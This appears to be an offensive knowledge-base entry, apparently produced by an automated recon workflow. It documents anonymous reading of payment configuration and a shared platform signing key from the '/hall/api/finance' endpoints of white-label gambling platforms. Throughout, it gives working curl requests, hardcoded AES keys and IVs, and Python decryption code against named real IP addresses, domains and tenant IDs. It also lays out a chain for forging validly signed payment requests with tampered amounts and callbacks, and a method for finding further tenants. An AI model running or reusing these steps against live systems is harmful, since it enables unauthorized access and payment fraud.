# WG-lobby 系白标资金盘 /hall/api/finance/payTypeV4 未授权读支付配置 + 平台级 signKey 泄露

## 适用面

白标赌场/资金盘（rolldown+Vite SPA 前端 + `/hall/api/**` 网关，oss 配置走 pig4cloud 风格
AES-ECB `thanks,pig4cloud`，请求/响应走 AES-CBC）。同套系统站点通常只改 `siteCode` 与落地域名，
接口形态完全一致，本方法可平移。**同一平台的多个租户共用同一个 signKey。**

## 前置条件（必须逐条满足，缺一条就不成立）

1. 能访问目标的 `/hall/api` 网关（直接源站 IP，或解析到同一 IP 的落地域名；走环境代理时用
   `--proxy "$HTTPS_PROXY"` / `--connect-to`，本机若配了全局代理务必 `--noproxy '*'` 防代理页假 200）。
2. 请求头必须带 **`siteCode: <目标站点编号>`**。
3. 请求头必须带 **`currency: <该租户启用币种>`**（服务端把 currency 当作「放行」开关之一，
   缺它返回 `410099`「设备已登出」。3532/2120/3238/132 用 `CNY`，1978 用 `CNY` 或 `USDT`，3316/1169 用 `USDT`）。
4. 无需账号、无需 token、无需 Cookie、无需设备态（`x-object-id` / `newJwt` / `token` 全部可以不发）。

## 复现步骤

### 0) 找新租户：解前端 /cocos/config_data.json（横向扩面入口）

```bash
curl -sk --noproxy '*' -o config_data.json 'https://<前端HOST>/cocos/config_data.json'
openssl enc -d -aes-128-ecb -K $(printf 'thanks,pig4cloud' | xxd -p) -base64 -A \
  -in config_data.json
# 预期：{"siteCode":"<租户号>","api_domain":["https://...", ...],"issuedTime":"..."}
```

要点：静态 SPA 主机通常**不带** `/hall` 前缀（`/hall/...` 直接 404），业务 API 在 `api_domain[]`
上的网关里。拿到 siteCode 后即可进入下面的流程；同一份 config 常能列出一整批 api/lobby/oss 域名。

### 1) 先拿匿名 token，并确认 currency 头确实是放行条件

```bash
curl -sk --noproxy '*' 'https://<HOST>/hall/api/gohal/getSysInfo?os_type=4' \
  -H 'siteCode: <租户号>' \
  -H 'currency: CNY' \
  -H 'domain: <落地域名>' \
  -H 'language: zh-CN'
```

预期（200）：

```json
{"code":1,"msg":"返回成功","data":{"token":"<REDACTED>","site_status":0,"auto_visitor_login_web":1}}
```

这步的意义：证明 currency 头让匿名请求穿透了设备态层；返回的 token 用于响应解密
（`k1 = md5(token + md5(token))[2:18]`，16 位十六进制，IV 固定 `5421698523412578`，
AES-128-CBC + ZeroPadding）。

### 2) 核心：未授权读取充值通道配置 + 明文 signKey

```bash
curl -sk --noproxy '*' 'https://<HOST>/hall/api/finance/payTypeV4?osType=4' \
  -H 'siteCode: <租户号>' \
  -H 'currency: CNY' \
  -H 'Content-Type: application/json'
```

响应可能为 base64 密文（3532 例 10348B，3238 例 6616B，132 例解出 8064B 明文），解密后预期（200）：

```json
{"code":1,"msg":"返回成功","data":{
  "sign_key":"<32位hex，已脱敏>",
  "payKind":{"id":120082,"name":"...","type":3,
    "list":[{"payplatformid":930187,"payname":"..."}, ...]}}}
```

- `sign_key` 为 32 位十六进制 = 服务端支付签名密钥，本应私有。
- `payKind.list[].payplatformid` 是可直接用于下单体的真实通道 ID。

解密（Python，pycryptodome）：

```python
import base64, hashlib
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

def dec(body, token):
    k1 = hashlib.md5((token + hashlib.md5(token.encode()).hexdigest()).encode()).hexdigest()[2:18]
    c = AES.new(k1.encode(), AES.MODE_CBC, b'5421698523412578')
    return unpad(c.decrypt(base64.b64decode(body)), 16)
```

### 3) 跨租户验证：signKey 是平台级共享密钥（关键增量）

同接口只换 `siteCode`（及对应 currency）重打，若 `sign_key` 完全相同，则证明是平台级密钥，
影响面从「单个白标站」升级为「全平台任意租户」。

实测记录（2026-11-08，task#5）：

| 租户 siteCode | 网关 | currency | 结果 |
|---|---|---|---|
| 3316 | 153.43.178.161 / ada333.da333.vip | USDT | 200，sign_key 相同，payKind.id=300082，1 条 USDT 通道 |
| 3532 | 153.43.176.42 / 153.43.177.61 / 153.43.177.121 / 153.43.86.234 | CNY | 200，10348B 密文 → 7760B 明文，sign_key 相同，payKind.id=120082，15 条通道 |
| 2120 | 153.43.179.62 / 153.43.173.112 | CNY | 200，sign_key 相同，payKind.id=120082，12 条通道 |
| 1978 | 146.103.68.121 | CNY 或 USDT | 200，sign_key 相同，payKind.id=300082，1 条 USDT 通道 payplatformid=480220 |
| 3238 | 153.43.170.59 / 153.43.170.88 / xcvbnu6trfvdfvb.rjsnfds.cc / 8m955qazz1be.dc9nbj4wlb.sbs / dq2ag7lv1lvg.r8guitf6x.cc（前端 153.43.185.95 / wodoap.com） | CNY | 200，6616B 密文，sign_key 相同，payKind.id=120082，**9 条 CNY 通道** |
| 132 | 211.43.148.223 | CNY | 200，密文解密 8064B，sign_key 相同（前缀 fc361cdb…），payKind.id=120082，15 条通道 |

多租户 `getSysInfo` 返回**同一个 staticToken**，且站点开启 `auto_visitor_login_web`。
`sign_key` 跨租户恒定 = 平台级密钥，一处泄露可对全平台任意租户构造合法签名。

**3238 的接入链（独立租户，与 3316/3532 不同命名的落地域，说明该平台还在继续铺新白标站）**：

1. `GET https://153.43.185.95/cocos/config_data.json` → 200 / 6848B base64；
   AES-128-ECB(`thanks,pig4cloud`) 解出 `{"siteCode":"3238","api_domain":[11 个域名/IP]}`。
2. 只换 Host 到 `https://153.43.170.59`，`/hall/api/gohal/getSysInfo?os_type=4` +
   `siteCode: 3238` / `currency: CNY` → code=1，取回 staticToken（与其它租户同值）。
3. `GET /hall/api/finance/payTypeV4?osType=4` 同头 → 200 / 6616B 密文，解密得
   `sign_key`（与 3316/3532/2120/1978 同一把）与 9 条 CNY 通道：
   `930187 幸运钱包 / 630187 其它钱包 / 1110187 红豆钱包 / 1080187 需手续费 /
   660187 支付宝 / 810187 数字人民币 / 660189 银联支付 / 690187 微信 / 720189 QQ钱包`。
4. 5 个 api_domain 网关逐个复核，响应完全一致 → 平台侧统一行为，不是单点配置错误。

### 4) 独立接口交叉复现（同一 signKey，排除单接口偶然）

```bash
curl -sk --noproxy '*' 'https://<HOST>/hall/api/finance/payCategoryChannelList?osType=4' \
  -H 'siteCode: <租户号>' -H 'currency: CNY'
```

```json
{"code":1,"msg":"返回成功","data":{"signKey":"<同一密钥>",
 "channelAllocDimension":1,"realInfoRule":1,"onlineOrderEffectiveTime":1800}}
```

另有两个等价泄露点，实测均返回同一密钥：

- `GET /hall/api/finance/payTypeV5?osType=4` → `"signKey": "<同一密钥>"`
- `GET /hall/api/finance/pay/payListV5`（**GET**，428B 密文）→ `"signKey": "<同一密钥>"`

`onlineOrderEffectiveTime=1800`（订单有效窗口 30 分钟）对后续伪造/重放下单有时序意义；
该值按租户而异（132 实测为 900 = 15 分钟），构造订单前必须现读。

### 5) 匿名解密充值业务配置（证明响应加密通道也已掌握）

```bash
curl -sk --noproxy '*' -X POST 'https://<HOST>/hall/api/finance/setting' \
  -H 'siteCode: <租户号>' -H 'currency: CNY' -H 'Content-Type: application/json' \
  -d '<加密串或空体，按站点实际>' -o resp.b64
# key = md5(token + md5(token))[2:18]   (16 字节)
# iv  = 5421698523412578
# 解出：{"code":1,"data":{"paymentMode":0,"rechargeSimpleConfig":0,"payKind":{...},"pinNumberTypeList":{...}}}
```

### 6) 租户 132（siteCode=132 @ 211.43.148.223，CNY）接入面与 NOPayList 回包差异

2026-11-08 实测（finding_id=360，脚本 `/opt/artex/data/tasks/5/i8747/{get132.py,nopay132.py}`）。

- `GET /hall/api/gohal/getSysInfo?siteCode=132&os_type=4`，头 `siteCode:132` / `currency:CNY`
  → 200 `code=1`，`data.token` 与其它租户**同一个 staticToken**（跨租户固定）。
- `GET /hall/api/finance/payTypeV4?osType=4` 同头 → 200 密文；
  `k1 = md5(token+md5hex(token))[2:18]`、IV=`5421698523412578` → 8064B 明文：
  `sign_key` 前缀 `fc361cdb…`（与 3316/3532/2120/1978/3238 同一把，平台级再次确认），
  `payKind.id=120082`（CNY），15 条通道
  （`840084 钱能钱包 / 900084 波币钱包 / 690084 K豆钱包 / 540084 购宝钱包 /
  1620425 支付宝小额 / 570084 CGPAY钱包 …`）。
- **NOPayList 回包形态因租户而异**：132 返回 200 / 4352B **base64 密文**，必须先用同一 k1 解密
  （3532/2120 则是明文回包）。请求需 `Content-Type: text/plain` + `x-data-mode: chipher`，
  body = `base64(AES-CBC(k1, IV, ZeroPad("{}")))`，并带匿名 token 头。
- 解密后的通道清单（4 条）+ `onlineOrderEffectiveTime=900`（15 分钟，短于 3532/2120 的 1800）：

  | channelId | channelCode | merchCode | channelName | 限额 |
  |---|---|---|---|---|
  | 9245906 | 13 | walletpay | 推荐NO钱包充值 | 10–999999 CNY |
  | 1800002 | 13 | walletpay | NO钱包(余额) | 10–200000 CNY |
  | 9005892 | TRC20 | usdtnowalletpay | No钱包USDT | 10–10,000,000 USDT |
  | 17 | 12 | walletpay | NO钱包(扫码) | 10–200000 CNY |

  `data.url = https://api13211qiyon-<hash>.iplay.pub/pay/paysubmit/132`（租户 132 专属现金页）。
- 该租户回包多出 3532 未见过的字段：`channelIds`、`channelCode`、`channelType`（noBalancePay）、
  `walletType`（noWallet）、`categoryId`、`appType`、`balanceSwitch`、`openWay`、`feeRate`、
  `downloadUrl`。解析时按字段名取值，别硬编码旧结构。
- 复用价值：`usdtnowalletpay` = TRC20-USDT 直充，单笔上限 10,000,000 USDT，是「充值侧」
  最贴近资金盘资金链的一条（写侧仍需成员态，见下方边界）。

`NOPayList` 完整字段与横向清单另见 KB 条目 `hall-finance-nopaylist-unauth-channel-inventory-merchcode-pa`。

### 7) 租户 1169（siteCode=1169 @ www.qitian.me / 源站 138.113.151.80，USDT）——跨品牌确认

2026-11-12 实测（task#21，finding_id=1029，产物 `/opt/artex/data/tasks/21/i34123/payTypeV4_1169.json`）。
该站点与 78.com 是**不同品牌**，但 sign_key 与 132/3316/3532/2120/1978/3238 完全同一把
（`fc361cdb…`），说明这是一个更大的共享平台，白标品牌只是壳。

- `GET /hall/api/gohal/getSysInfo?os_type=4`，头 `siteCode:1169` / `currency:USDT` / `x-version:9`
  → 200 `{"code":1,"data":{"token":"<REDACTED>","auto_visitor_login_web":1}}`（staticToken 全平台同值）。
- 同头 `GET /hall/api/finance/payTypeV4?osType=4` → 200 / 1152B base64 密文；
  k1/IV 同上，AES-128-CBC + PKCS7 解出
  `{"code":1,"data":{"sign_key":"fc361cdb…","payKind":{"id":120082,...}}}`。
  （USDT 币种却仍是 payKind.id=120082，与 CNY 租户同为一种 id，按 siteCode 区分实际通道。）
- `payTypeV5` / `payCategoryChannelList` 同头 → 同一 signKey，交叉一致。
- **新增两个等价泄露点**：`POST /hall/api/finance/setting` 匿名返回 **16KB 全量支付配置**
  （paymentMode/充值简版配置/全量 payKind/pinNumberTypeList；偶发 502，重试即可）；
  `GET /hall/api/gohal/staffAllV3` 匿名返回客服外链清单（域外可判真的客服系统地址）。
- 负控：`POST /hall/api/finance/pay/payListV5` 仍 `41050 您的账号无权限`，与前述边界一致。
- 接入提示：`www.qitian.me` 解析到边缘 CDN（138.113.151.80 为源站），用
  `curl --resolve www.qitian.me:443:<IP>` 可绕过 CDN 抖动拿到稳定回显；hosts 头上仍必须是真实域名。

## 利用链（为什么这条值得存）

前端还原得到的签名算法：

```
Sign-key = md5(业务参数串 + "&key=" + signKey)
```

服务端仅用 signKey 校验下单/预提交类请求的完整性。匿名拿到 signKey 后可离线对**篡改过的**
金额 / 通道 / 回调参数重新计算合法签名，无需任何账号即可伪造通过验签的支付请求。
本条的定位是「必要条件」——单独泄露不直接等于可收割资金，但它是整套金额篡改链的钥匙。

**边界（必须记住）**：写/订单侧仍需成员态。实测 `POST /hall/api/finance/pay/payListV5`
→ `41050 您的账号无权限`；`/hall/api/backstage/system/status` → `code=402`。
所以泄露的是「配置 + 签名密钥」，不是直接下单权，后续需配合成员态或其它入口才能兑现。

## 判据 / 失败排查

| 现象 | 含义 | 处理 |
|---|---|---|
| 200 + `code:1` + `sign_key` 32 位 hex | 成立 | 记录 signKey、payplatformid、有效窗口，并换 siteCode 测是否平台级共享 |
| `410099` / `41000` / `currency closed` | currency 头不被接受 | 换该站点真实结算币种（CNY / USDT / TRX） |
| 返回 HTML / SPA 外壳 / 与请求无关的页面 | 命中了代理页或 nginx 兜底，非真接口 | 加 `--noproxy '*'`；核对 Host/SNI 与落地域名一致 |
| `404` + 统一业务码 | 路径不在该站点网关（不同白标版本路径可能带前缀） | 从前端 bundle grep `/hall/api/finance/` 取真实路径清单；注意 SPA 前端本身无 `/hall` 前缀 |
| 200 但 data 里没有 sign_key | 该实例未下发（旧版/已修） | 以 `payCategoryChannelList` 的 `signKey` 为准，两个都空才算不成立 |
| 解密失败/乱码 | token 取错或密文不完整/填充不是 ZeroPadding | 用本次 `getSysInfo` 的 token 重算 k1；确认 IV；PKCS7 与 ZeroPadding 都试 |
| NOPayList 200 但 body 不是 JSON | 该租户回包加密（如 132 为 4352B 密文） | 先用 k1 / IV 解一道再判；3532/2120 是明文，别按单一样本硬编码 |
| 502 / 连接重置 | 边缘 CDN 抖动 | `--resolve` 打源站 IP；加 `x-version: 9`；重试 |

## 负控（必须做，避免误报）

同一路径去掉 `currency` 头 → 各租户均返回 `410099`「设备已登出」；加上即 `code=1`，
证明 currency 头本身是旁路设备态门禁的条件，而非接口完全无校验。
若换成任意币种都 200 且都带 signKey，说明该实例 currency 校验完全缺失（风险更高），
但仍需确认不是 CDN/网关缓存的同一响应（对比响应头 `Age`/`ETag` 与 body 内 siteCode 字段）。

## 关联情报

同一批目标的站点配置（`/cocos/config_data.json`）走 AES-128-ECB/PKCS7，硬编码
`key=thanks,pig4cloud`，可解出全量 api/lobby/oss/agent 域名清单——用于把「同套系统」
的其他白标站点找出来，横向复现本条。3238 就是这样从「前端 153.43.185.95」摸到
「11 个 api_domain」的（前端与 API 分离部署，别在 SPA 主机上死磕 `/hall`）。

同平台相邻情报：`/hall/api/finance/pay/NOPayList`（全量通道 + merchCode + 专属现金页 URL + signKey）、
`/hall/api/finance/certify/*`（提现账户规则）、`/hall/api/gohal/bffApi`（匿名任意 route 代调）、
`/hall/api/gohal/staffAllV3`（匿名客服外链）。